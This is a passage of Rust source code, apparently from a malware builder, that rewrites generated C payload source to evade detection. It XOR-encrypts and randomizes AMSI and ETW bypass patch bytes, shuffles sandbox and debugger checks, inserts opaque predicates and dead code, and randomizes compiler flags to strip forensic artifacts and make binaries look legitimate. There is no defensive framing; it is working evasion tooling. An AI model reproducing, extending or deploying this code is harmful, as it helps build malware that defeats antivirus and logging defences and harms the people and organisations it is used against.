        *source = source.replace("> 500.0)", &format!("> {}.0)", 400 + rng.gen_range(50..200)));
    }
}

/// Generate an arithmetic expression that evaluates to `val`.
fn obfuscate_int(val: i64, rng: &mut impl Rng) -> String {
    match rng.gen_range(0..4) {
        0 => {
            let a = rng.gen_range(1..100) as i64;
            format!("({} + {})", val - a, a)
        }
        1 => {
            let a = rng.gen_range(1..100) as i64;
            format!("({} - {})", val + a, a)
        }
        2 => {
            // find small factor
            if val > 1 && val % 2 == 0 {
                format!("({} * 2)", val / 2)
            } else {
                let a = rng.gen_range(1..50) as i64;
                format!("({} + {})", val - a, a)
            }
        }
        _ => {
            let a = rng.gen_range(1..256) as i64;
            format!("({} ^ {})", val ^ a, a)
        }
    }
}

/// XOR-encrypt known patch byte arrays (AMSI/ETW) with a multi-byte key
/// to prevent trivial brute-force recovery of the original shellcode bytes.
/// Additionally randomizes the underlying HRESULT/opcode per build.
fn obfuscate_patch_bytes(source: &mut String, rng: &mut impl Rng) {
    // AMSI patch: randomly pick a failing HRESULT per build
    // Each produces `mov eax, HRESULT; ret` (B8 xx xx xx xx C3)
    let amsi_hresults: &[u32] = &[
        0x80070057, // E_INVALIDARG (original)
        0x80004001, // E_NOTIMPL
        0x80004005, // E_FAIL
        0x80070005, // E_ACCESSDENIED
    ];

    let amsi_pattern = "uint8_t patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };";
    if source.contains(amsi_pattern) {
        let hresult = amsi_hresults[rng.gen_range(0..amsi_hresults.len())];
        let hr_bytes = hresult.to_le_bytes();
        let raw: [u8; 6] = [0xB8, hr_bytes[0], hr_bytes[1], hr_bytes[2], hr_bytes[3], 0xC3];

        let key: [u8; 4] = [
            rng.gen_range(0x01..=0xFFu8), rng.gen_range(0x01..=0xFFu8),
            rng.gen_range(0x01..=0xFFu8), rng.gen_range(0x01..=0xFFu8),
        ];
        let enc: Vec<String> = raw.iter().enumerate()
            .map(|(i, b)| format!("0x{:02X}", b ^ key[i % 4]))
            .collect();
        let replacement = format!(
            "uint8_t patch[] = {{ {} }};\n    \
             {{uint8_t _k[]={{0x{:02X},0x{:02X},0x{:02X},0x{:02X}}};\
             for(int _pi=0;_pi<(int)sizeof(patch);_pi++) patch[_pi]^=_k[_pi%4];}}",
            enc.join(", "), key[0], key[1], key[2], key[3]
        );
        *source = source.replace(amsi_pattern, &replacement);
    }

    // ETW patch: randomly pick between equivalent "return 0" encodings
    let etw_variants: &[&[u8]] = &[
        &[0x33, 0xC0, 0xC3],                         // xor eax, eax; ret
        &[0x2B, 0xC0, 0xC3],                         // sub eax, eax; ret
        &[0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3],       // mov eax, 0; ret
    ];

    let etw_pattern = "uint8_t patch[] = { 0x33, 0xC0, 0xC3 };";
    if source.contains(etw_pattern) {
        let variant = etw_variants[rng.gen_range(0..etw_variants.len())];

        let key: [u8; 4] = [
            rng.gen_range(0x01..=0xFFu8), rng.gen_range(0x01..=0xFFu8),
            rng.gen_range(0x01..=0xFFu8), rng.gen_range(0x01..=0xFFu8),
        ];
        let enc: Vec<String> = variant.iter().enumerate()
            .map(|(i, b)| format!("0x{:02X}", b ^ key[i % 4]))
            .collect();
        let replacement = format!(
            "uint8_t patch[] = {{ {} }};\n    \
             {{uint8_t _k[]={{0x{:02X},0x{:02X},0x{:02X},0x{:02X}}};\
             for(int _pi=0;_pi<(int)sizeof(patch);_pi++) patch[_pi]^=_k[_pi%4];}}",
            enc.join(", "), key[0], key[1], key[2], key[3]
        );
        *source = source.replace(etw_pattern, &replacement);
    }
}

// ── Layer 5: Code Block Reordering ───────────────────────────────────

fn reorder_evasion_calls(source: &mut String, rng: &mut impl Rng) {
    reorder_init_all(source, rng);
    reorder_sandbox_checks(source, rng);
    reorder_debug_checks(source, rng);
}

fn reorder_init_all(source: &mut String, rng: &mut impl Rng) {
    // Find the inline evasion_init_all function by structure: `(void) {\n#ifdef`
    let fn_start_pattern = "(void) {\n#ifdef";
    let fn_start = match source.find(fn_start_pattern) {
        Some(pos) => pos,
        None => return,
    };

    let body_start = fn_start + "(void) {\n".len();
    let rest = &source[body_start..];
    let closing_brace = match rest.find("\n}\n") {
        Some(pos) => body_start + pos,
        None => return,
    };

    let body = &source[body_start..closing_brace];

    // Parse #ifdef...#endif blocks
    let mut blocks: Vec<String> = Vec::new();
    let mut sleep_block: Option<String> = None;
    let mut current_block = String::new();
    let mut in_block = false;

    for line in body.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("#ifdef") {
            in_block = true;
            current_block.clear();
            current_block.push_str(line);
            current_block.push('\n');
        } else if trimmed == "#endif" && in_block {
            current_block.push_str(line);
            current_block.push('\n');
            in_block = false;
            if current_block.contains("EVASION_DELAYED_EXEC") {
                sleep_block = Some(current_block.clone());
            } else {
                blocks.push(current_block.clone());
            }
        } else if in_block {
            current_block.push_str(line);
            current_block.push('\n');
        }
    }

    if blocks.is_empty() {
        return;
    }

    blocks.shuffle(rng);

    let mut new_body = String::new();
    if let Some(sb) = sleep_block {
        new_body.push_str(&sb);
    }
    for block in &blocks {
        new_body.push_str(block);
    }

    let old_section = &source[body_start..closing_brace];
    *source = source.replacen(old_section, &new_body, 1);
}

fn reorder_sandbox_checks(source: &mut String, rng: &mut impl Rng) {
    reorder_call_sequence(source, rng);
}

fn reorder_debug_checks(source: &mut String, rng: &mut impl Rng) {
    reorder_call_sequence(source, rng);
}

/// Find consecutive sequences of function calls (lines matching `identifier();`)
/// and shuffle their order.
fn reorder_call_sequence(source: &mut String, rng: &mut impl Rng) {
    let lines: Vec<&str> = source.lines().collect();
    let mut sequences: Vec<(usize, usize)> = Vec::new();
    let mut seq_start: Option<usize> = None;
    let mut seq_len = 0;

    for (i, line) in lines.iter().enumerate() {
        let trimmed = line.trim();
        if trimmed.ends_with("();")
            && !trimmed.starts_with("//")
            && !trimmed.starts_with('#')
            && !trimmed.contains("return")
        {
            if seq_start.is_none() {
                seq_start = Some(i);
                seq_len = 1;
            } else {
                seq_len += 1;
            }
        } else {
            if let Some(start) = seq_start {
                if seq_len >= 3 {
                    sequences.push((start, start + seq_len));
                }
            }
            seq_start = None;
            seq_len = 0;
        }
    }
    if let Some(start) = seq_start {
        if seq_len >= 3 {
            sequences.push((start, start + seq_len));
        }
    }

    if sequences.is_empty() {
        return;
    }

    let mut new_lines: Vec<String> = lines.iter().map(|l| l.to_string()).collect();
    for (start, end) in sequences.iter().rev() {
        let mut block: Vec<String> = new_lines[*start..*end].to_vec();
        block.shuffle(rng);
        new_lines.splice(*start..*end, block);
    }

    *source = new_lines.join("\n");
}

// ── Layer 6: Opaque Predicates ───────────────────────────────────────

const ALWAYS_TRUE: &[&str] = &[
    "((GetCurrentProcessId() | 1) != 0)",
    "(sizeof(void*) == 4 || sizeof(void*) == 8)",
    "((unsigned int)(GetTickCount() | 1) > 0)",
    "((sizeof(DWORD) * 2) == 8)",
    "(sizeof(DWORD) <= sizeof(DWORD_PTR))",
];

const DEAD_CODE: &[&str] = &[
    "if (sizeof(void*) == 3) { volatile int _dd = 1; (void)_dd; }",
    "if (GetCurrentProcessId() == 0) { volatile int _dd = 2; (void)_dd; }",
    "if (sizeof(DWORD) == 7) { volatile int _dd = 3; (void)_dd; }",
];

fn insert_opaque_predicates(source: &mut String, rng: &mut impl Rng) {
    let lines: Vec<String> = source.lines().map(|l| l.to_string()).collect();
    let mut result: Vec<String> = Vec::with_capacity(lines.len() + 16);
    let num_predicates = rng.gen_range(2..=5);

    // Find candidates inside function bodies
    let mut brace_depth: i32 = 0;
    let mut paren_depth: i32 = 0;
    let mut in_function = false;
    let mut candidates: Vec<usize> = Vec::new();

    for (i, line) in lines.iter().enumerate() {
        let trimmed = line.trim();
        let old_depth = brace_depth;
        let paren_before = paren_depth; // paren depth BEFORE this line
        let (opens, closes) = count_braces(trimmed);
        brace_depth += opens - closes;
        paren_depth += count_open_parens(trimmed);

        if old_depth == 0 && brace_depth >= 1 && is_function_body_open(trimmed) {
            in_function = true;
        }
        if in_function && brace_depth <= 0 {
            in_function = false;
        }

        // Candidate: must be a complete statement (ends with ';'), inside a
        // function, with balanced parens (not a multi-line call continuation),
        // and must look like executable code (not a declaration or directive).
        // paren_before == 0 ensures we're not on a continuation of a multi-line call.
        // Also reject if previous line ends with continuation operator (=, comma, etc.)
        let prev_is_continuation = i > 0 && is_continuation_line(&lines[i - 1]);
        if in_function
            && brace_depth >= 1
            && old_depth >= 1  // skip function opening line
            && paren_before == 0
            && paren_depth == 0
            && !prev_is_continuation
            && trimmed.ends_with(';')
            && !trimmed.starts_with("//")
            && !trimmed.starts_with('#')
            && !trimmed.starts_with("static")
            && !trimmed.starts_with("typedef")
            && !trimmed.starts_with("const ")
            && trimmed.len() > 10
            // Skip lines that look like variable declarations (no function call)
            && trimmed.contains('(')
        {
            candidates.push(i);
        }
    }

    candidates.shuffle(rng);
    let wrap_set: Vec<usize> = candidates.into_iter().take(num_predicates).collect();
    let mut applied = 0;

    for (i, line) in lines.iter().enumerate() {
        if wrap_set.contains(&i) && applied < num_predicates {
            let indent = &line[..line.len() - line.trim_start().len()];
            let pred = ALWAYS_TRUE[rng.gen_range(0..ALWAYS_TRUE.len())];

            // Insert as a standalone dead-code block BEFORE the original line.
            // This avoids creating a new scope that would trap variable
            // declarations and make them invisible to subsequent code.
            result.push(format!(
                "{}if (!{}) {{ volatile int _dd = 0; (void)_dd; }}",
                indent, pred
            ));
            result.push(line.clone());

            if rng.gen_bool(0.4) {
                let dead = DEAD_CODE[rng.gen_range(0..DEAD_CODE.len())];
                result.push(format!("{}{}", indent, dead));
            }
            applied += 1;
        } else {
            result.push(line.clone());
        }
    }

    *source = result.join("\n");
}

// ── Layer 7: Compile-Time Variation ──────────────────────────────────

fn vary_compiler_flags(rng: &mut impl Rng) -> Vec<String> {
    let mut flags: Vec<String> = Vec::new();

    // Random optimization level
    let opt_levels = ["-O1", "-O2", "-O3", "-Os"];
    flags.push(opt_levels[rng.gen_range(0..opt_levels.len())].to_string());

    flags.push(format!(
        "--param=max-inline-insns-auto={}",
        rng.gen_range(10..80)
    ));

    // Always strip GCC version string from binary (forensic artifact)
    flags.push("-fno-ident".to_string());

    if rng.gen_bool(0.5) {
        flags.push("-fno-unwind-tables".to_string());
    }
    if rng.gen_bool(0.3) {
        flags.push("-fno-jump-tables".to_string());
    }
    if rng.gen_bool(0.4) {
        flags.push("-fomit-frame-pointer".to_string());
    }
    if rng.gen_bool(0.3) {
        flags.push("-fno-plt".to_string());
    }
    if rng.gen_bool(0.3) {
        flags.push("-fno-exceptions".to_string());
    }

    // Dead-code elimination — remove unused functions/data from final binary
    if rng.gen_bool(0.6) {
        flags.extend([
            "-fdata-sections".to_string(),
            "-ffunction-sections".to_string(),
            "-Wl,--gc-sections".to_string(),
        ]);
    }

    // Modern PE flags — makes binary look like legitimate modern software
    flags.push("-Wl,--dynamicbase".to_string());
    flags.push("-Wl,--nxcompat".to_string());
    flags.push("-Wl,--high-entropy-va".to_string());

    // Random -D noise defines
    let num_defines = rng.gen_range(3..=6);
    for _ in 0..num_defines {
        let name = format!("_CFG_{:08X}", rng.gen::<u32>());
        flags.push(format!("-D{}={}", name, rng.gen::<u32>()));
    }

    // Random section alignment
    if rng.gen_bool(0.4) {
        let alignments = [0x200, 0x400, 0x1000];
        let align = alignments[rng.gen_range(0..alignments.len())];
        flags.push(format!("-Wl,--section-alignment,0x{:X}", align));
    }

    // Randomize PE timestamp
    if rng.gen_bool(0.5) {
        flags.push("-Wl,--no-insert-timestamp".to_string());
    }

    flags
}
